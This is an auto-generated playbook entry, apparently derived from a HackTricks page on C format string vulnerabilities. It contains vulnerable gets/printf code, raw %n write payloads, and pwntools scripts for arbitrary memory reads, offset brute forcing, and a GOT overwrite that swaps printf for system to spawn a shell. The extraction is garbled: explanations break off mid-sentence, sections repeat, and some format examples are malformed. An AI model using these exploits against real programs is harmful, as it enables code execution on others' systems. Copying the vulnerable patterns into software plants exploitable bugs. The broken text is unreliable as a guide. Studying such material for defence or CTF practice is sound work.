# Format Strings

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C234F1738EAC39B`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/format-strings/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/format-strings/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

In C printf is a function that can be used to print some string. The first parameter this function expects is the raw text with the formatters. The following parameters expected are the values to substitute the formatters from the raw text. Other vulnerable functions are sprintf() and fprintf(). The vulnerability appears when an attacker text is used as the first argument to this function. The attacker will be able to craft a special input abusing the printf format string capabilities to read and write any data in any address (readable/writable). Being able this way to execute arbitrary code.

## Concept

In C printf is a function that can be used to print some string. The first parameter this function expects is the raw text with the formatters. The following parameters expected are the values to substitute the formatters from the raw text. Other vulnerable functions are sprintf() and fprintf(). The vulnerability appears when an attacker text is used as the first argument to this function. The attacker will be able to craft a special input abusing the printf format string capabilities to read and write any data in any address (readable/writable). Being able this way to execute arbitrary code.

## Objective

Reproduce the documented solution for Format Strings and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Formatters:
- Formatters: (command 2)
- Formatters: (command 3)
- Accessing Pointers

## Tools

python, pwntools, strings, file

## Phases

### analysis: Formatters:

Examples: Vulnerable example: Normal Use: With Missing Arguments: fprintf vulnerable:

```bash
%08x —> 8 hex bytes
%d —> Entire
%u —> Unsigned
%s —> String
%p —> Pointer
%n —> Number of written bytes
%hn —> Occupies 2 bytes instead of 4
$X —> Direct access, Example: ("%3$d", var1, var2, var3) —> Access to var3
```

### analysis: Formatters: (command 2)

Examples: Vulnerable example: Normal Use: With Missing Arguments: fprintf vulnerable:

```c
char buffer[30];
gets(buffer);  // Dangerous: takes user input without restrictions.
printf(buffer);  // If buffer contains "%x", it reads from the stack.
```

### analysis: Formatters: (command 3)

Examples: Vulnerable example: Normal Use: With Missing Arguments: fprintf vulnerable:

```c
int value = 1205;
printf("%x %x %x", value, value, value);  // Outputs: 4b5 4b5 4b5
```

### analysis: **Accessing Pointers**

The format %$x, where n is a number, allows to indicate to printf to select the n parameter (from the stack). So if you want to read the 4th param from the stack using printf you could do: and you would read from the first to the forth param. Or you could do: and read directly the forth. Notice that the attacker controls the printf parameter, which basically means that his input is going to be in the stack when printf is called, which means that he could write specific memory addresses in the st

```c
printf("%x %x %x %x")
```

### analysis: **Accessing Pointers** (command 2)

The format %$x, where n is a number, allows to indicate to printf to select the n parameter (from the stack). So if you want to read the 4th param from the stack using printf you could do: and you would read from the first to the forth param. Or you could do: and read directly the forth. Notice that the attacker controls the printf parameter, which basically means that his input is going to be in the stack when printf is called, which means that he could write specific memory addresses in the st

```c
printf("$4%x")
```

### analysis: **Arbitrary Read**

It's possible to use the formatter %n$s to make printf get the address situated in the n position, following it and print it as if it was a string (print until a 0x00 is found). So if the base address of the binary is 0x8048000, and we know that the user input starts in the 4th position in the stack, it's possible to print the starting of the binary with: {% hint style="danger" %} Note that you cannot put the address 0x8048000 at the beginning of the input because the string will be cat in 0x00

```python
from pwn import *

p = process('./bin')

payload = b'%6$s' #4th param
payload += b'xxxx' #5th param (needed to fill 8bytes with the initial input)
payload += p32(0x8048000) #6th param

p.sendline(payload)
log.info(p.clean()) # b'\x7fELF\x01\x01\x01||||'
```

### analysis: Find offset

To find the offset to your input you could send 4 or 8 bytes (0x41414141) followed by %1$x and increase the value till retrieve the A's. Brute Force printf offset

```python
# Code from https://www.ctfrecipes.com/pwn/stack-exploitation/format-string/data-leak

from pwn import *

# Iterate over a range of integers 
for i in range(10):
    # Construct a payload that includes the current integer as offset
    payload = f"AAAA%{i}$x".encode()

    # Start a new process of the "chall" binary
    p = process("./chall")

    # Send the payload to the process
    p.sendline(payload)

    # Read and store the output of the process
    output = p.clean()

    # Check if the string "41414141" (hexadecimal representation of "AAAA") is in the output
    if b"41414141" in output:
        # If the string is found, log the success message and break out of the loop
        log.success(f"User input is at offset : {i}")
        break

    # Close the process
    p.close()
```

### analysis: **Arbitrary Write**

The formatter $%n writes the number of written bytes in the indicated address in the \ param in the stack. If an attacker can write as many char as he will with printf, he is going to be able to make $%n write an arbitrary number in an arbitrary address. Fortunately, to write the number 9999, it's not needed to add 9999 "A"s to the input, in order to so so it's possible to use the formatter %.%$n to write the number in the address pointed by the num position. However, note that usually in order

```bash
AAAA%.6000d%4\$n —> Write 6004 in the address indicated by the 4º param
AAAA.%500\$08x —> Param at offset 500
```

### analysis: **Arbitrary Write** (command 2)

The formatter $%n writes the number of written bytes in the indicated address in the \ param in the stack. If an attacker can write as many char as he will with printf, he is going to be able to make $%n write an arbitrary number in an arbitrary address. Fortunately, to write the number 9999, it's not needed to add 9999 "A"s to the input, in order to so so it's possible to use the formatter %.%$n to write the number in the address pointed by the num position. However, note that usually in order

```bash
python -c 'print "\x26\x97\x04\x08"+"\x24\x97\x04\x08"+ "%.49143x" + "%4$hn" + "%.15408x" + "%5$hn"'
```

### analysis: Pwntools Template

You can find a template to prepare a exploit for this kind of vulnerability in: {% content-ref url="format-strings-template.md" %} format-strings-template.md {% endcontent-ref %} Or this basic example from here:

```python
from pwn import *

elf = context.binary = ELF('./got_overwrite-32')
libc = elf.libc
libc.address = 0xf7dc2000       # ASLR disabled

p = process()

payload = fmtstr_payload(5, {elf.got['printf'] : libc.sym['system']})
p.sendline(payload)

p.clean()

p.sendline('/bin/sh')

p.interactive()
```

### analysis: Formatters:

Examples: Vulnerable example: Normal Use: With Missing Arguments:

```bash
%08x —> 8 hex bytes
%d —> Entire
%u —> Unsigned
%s —> String
%n —> Number of written bytes
%hn —> Occupies 2 bytes instead of 4
$X —> Direct access, Example: ("%3$d", var1, var2, var3) —> Access to var3
```

### analysis: Formatters: (command 2)

Examples: Vulnerable example: Normal Use: With Missing Arguments:

```c
char buffer[30];
gets(buffer);  // Dangerous: takes user input without restrictions.
printf(buffer);  // If buffer contains "%x", it reads from the stack.
```

### analysis: Formatters: (command 3)

Examples: Vulnerable example: Normal Use: With Missing Arguments:

```c
int value = 1205;
printf("%x %x %x", value, value, value);  // Outputs: 4b5 4b5 4b5
```

### analysis: **Arbitrary Read**

It's possible to use the formatter $n%s to make printf get the address situated in the n position, following it and print it as if it was a string (print until a 0x00 is found). So if the base address of the binary is 0x8048000, and we know that the user input starts in the 4th position in the stack, it's possible to print the starting of the binary with: {% hint style="danger" %} Note that you cannot put the address 0x8048000 at the begining of the input because the string will be cat in 0x00 a

```python
from pwn import *

p = process('./bin')

payload = b'%6$p' #4th param
payload += b'xxxx' #5th param (needed to fill 8bytes with the initial input)
payload += p32(0x8048000) #6th param

p.sendline(payload)
log.info(p.clean()) # b'\x7fELF\x01\x01\x01||||'
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/format-strings/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/format-strings/README.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/reversing-and-exploiting/linux-exploiting-basic-esp/format-strings/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
